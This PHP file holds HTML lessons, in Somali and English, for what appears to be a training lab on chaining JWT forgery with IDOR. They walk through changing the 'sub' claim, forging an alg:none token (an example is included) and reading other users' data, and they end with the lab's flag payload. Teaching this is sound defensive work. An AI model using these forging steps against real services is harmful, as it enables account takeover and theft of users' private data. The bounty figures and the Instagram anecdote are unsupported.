<?php
$__lessons = [];

$__lessons['lesson'] = <<<'HTMLEND'
<div class="ls">
<h3>⛓️ JWT + IDOR Chain Attack</h3>
<p>JWT IDOR chain: JWT-ka decode garei, sub/user_id claim bedel, forge token, use forged token si aad user kale data u gaadho. JWT manipulation + IDOR = horizontal privilege escalation!</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">JWT + IDOR Chain</span><button class="cb-copy">⧉ Copy</button></div><pre><code>Step 1: Get your JWT
  {"sub":"1","role":"user","email":"you@test.com"}
  
Step 2: Find IDOR vulnerable endpoint
  GET /api/users/1/data → your data
  GET /api/users/2/data → IDOR!
  
Step 3: Decode JWT, change sub claim
  {"sub":"2","role":"user",...}  ← changed to user 2!
  
Step 4: Forge JWT (alg:none or cracked secret)
  Sign with empty sig (alg:none)
  
Step 5: Send forged token to IDOR endpoint
  Authorization: Bearer FORGED_TOKEN
  GET /api/users/2/data
  
Step 6: Server checks JWT (trusts sub=2)
  Returns user 2's private data! 💥</code></pre></div>
<div class="ls">
<h3>🎯 Why Chains are Critical</h3>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Impact Assessment</span><button class="cb-code">⧉ Copy</button></div><pre><code>Individual bugs:
  IDOR alone:      P2 High    ($1k-$5k bounty)
  JWT weakness:    P2 High    ($1k-$5k bounty)
  
Chained attack:
  JWT + IDOR:      P1 Critical ($10k-$50k bounty!)
  
  Reason: Attacker can access ANY user account
  → Full horizontal privilege escalation
  → Data breach of all users!

Real example:
  Instagram 2019: JWT weakness + user ID IDOR
  = Access to any private account
  = $30,000 bounty!</code></pre></div>
<div class="ib ib-tip"><span class="ib-icon">🎯</span><div class="ib-body"><b>Lab 14:</b> JWT decode → sub claim bedel → forge token → kale user data hel!</div></div>
HTMLEND;

$__lessons[1] = <<<'HTMLEND'
<div class="ls"><h3>📚 JWT + IDOR Chain</h3>
<p>Chain attack: JWT manipulation + IDOR isku dar. JWT decode gareey, user ID bedel, forge gareey (alg:none ama cracked secret), forged token isticmaal IDOR endpoint-ka. Combined = maximum impact!</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Chain Overview</span><button class="cb-copy">⧉ Copy</button></div><pre><code>JWT Weakness (alg:none):
  → Can forge any JWT claims
  
IDOR:
  → Endpoint uses JWT sub as user ID
  → No ownership verification
  
Combined:
  → Forge JWT with sub = any user
  → Access any user's private data
  → ALL ACCOUNTS compromised!</code></pre></div>
<div class="ib ib-info"><span class="ib-icon">💡</span><div class="ib-body"><b>Hint:</b> modify jwt then idor — combined attack</div></div>
HTMLEND;

$__lessons[2] = <<<'HTMLEND'
<div class="ls"><h3>📚 Chain Step 1 — Decode JWT</h3>
<p>Marka hore JWT-ka decode garei si aad structure-ka u aragto. jwt.io ama browser console isticmaal. sub claim = user ID. role = current permissions. exp = expiry.</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Decode and Analyze</span><button class="cb-copy">⧉ Copy</button></div><pre><code>Your JWT payload decoded:
{
  "sub": "1234",          ← Your user ID
  "email": "you@test.com",
  "role": "user",
  "iat": 1700000000,
  "exp": 1700086400
}

Interesting findings:
  - sub = "1234" → try sub = "1" (admin?)
  - role = "user" → try "admin"
  - exp in future → token still valid

Next: change sub to another user's ID!</code></pre></div>
<div class="ib ib-info"><span class="ib-icon">💡</span><div class="ib-body"><b>Hint:</b> decode jwt — read token claims</div></div>
HTMLEND;

$__lessons[3] = <<<'HTMLEND'
<div class="ls"><h3>📚 Chain Step 2 — Modify Claims</h3>
<p>Sub claim bedel + forge token. alg:none attack isticmaal haddii server vulnerable yahay: header alg→none, payload sub bedel, signature tuur. Server trusts forged token!</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Modify and Forge</span><button class="cb-copy">⧉ Copy</button></div><pre><code>Original: sub="1234" (you)
Modified: sub="1"    (admin user!)
         sub="5678"  (another user)

Forge with alg:none:
  Header: {"alg":"none","typ":"JWT"}
  Payload: {"sub":"1","role":"admin",...}
  Sig: (empty)
  
  Token: eyJhbGciOiJub25lIn0.eyJzdWIiOiIxIn0.

Send: Authorization: Bearer (forged token)
→ Server trusts sub="1" → admin data!</code></pre></div>
<div class="ib ib-info"><span class="ib-icon">💡</span><div class="ib-body"><b>Hint:</b> modify user id in jwt — change sub claim</div></div>
HTMLEND;

$__lessons[4] = <<<'HTMLEND'
<div class="ls"><h3>📚 Chain Impact</h3>
<p>JWT + IDOR chain waxay keentaa horizontal privilege escalation. Attacker wuxuu access gareyn karaa dhammaan user-yada private data. P1 Critical bug bounty = $10k-$50k+!</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Full Impact</span><button class="cb-copy">⧉ Copy</button></div><pre><code>With JWT + IDOR chain:
  Access user 1: admin account data
  Access user 2: Alice's private posts
  Access user 3: Bob's payment info
  Access user N: ANY user's data!
  
This is a DATA BREACH of ALL users!
  
Bug bounty: P1 Critical
  HackerOne average: $15,000
  Some programs: $50,000+</code></pre></div>
<div class="ib ib-tip"><span class="ib-icon">🎯</span><div class="ib-body"><b>Lab 14:</b> JWT sub claim bedel → forge → kale user data hel!</div></div>
<div class="ib ib-info"><span class="ib-icon">💡</span><div class="ib-body"><b>Hint:</b> access other accounts — horizontal escalation</div></div>
HTMLEND;

$__lessons['flag'] = <<<'HTMLEND'
<div class="ls">
<h3>🚩 Lab 14 — Flag Hel</h3>
<p>Casharaka waa dhammaatay! Hadda lab-ka fur, payload geli, flag-ka copy garei.</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Payload</span><button class="cb-copy">⧉ Copy</button></div><pre><code>JWT sub claim: "1234" → "1"
alg:none token forge
→ Admin user data access!</code></pre></div>
<div class="ib ib-tip"><span class="ib-icon">🎯</span><div class="ib-body"><b>Tallaabada:</b> Lab 14 → JWT sub bedel → forge → IDOR → kale user data → flag!</div></div>
HTMLEND;

return $__lessons;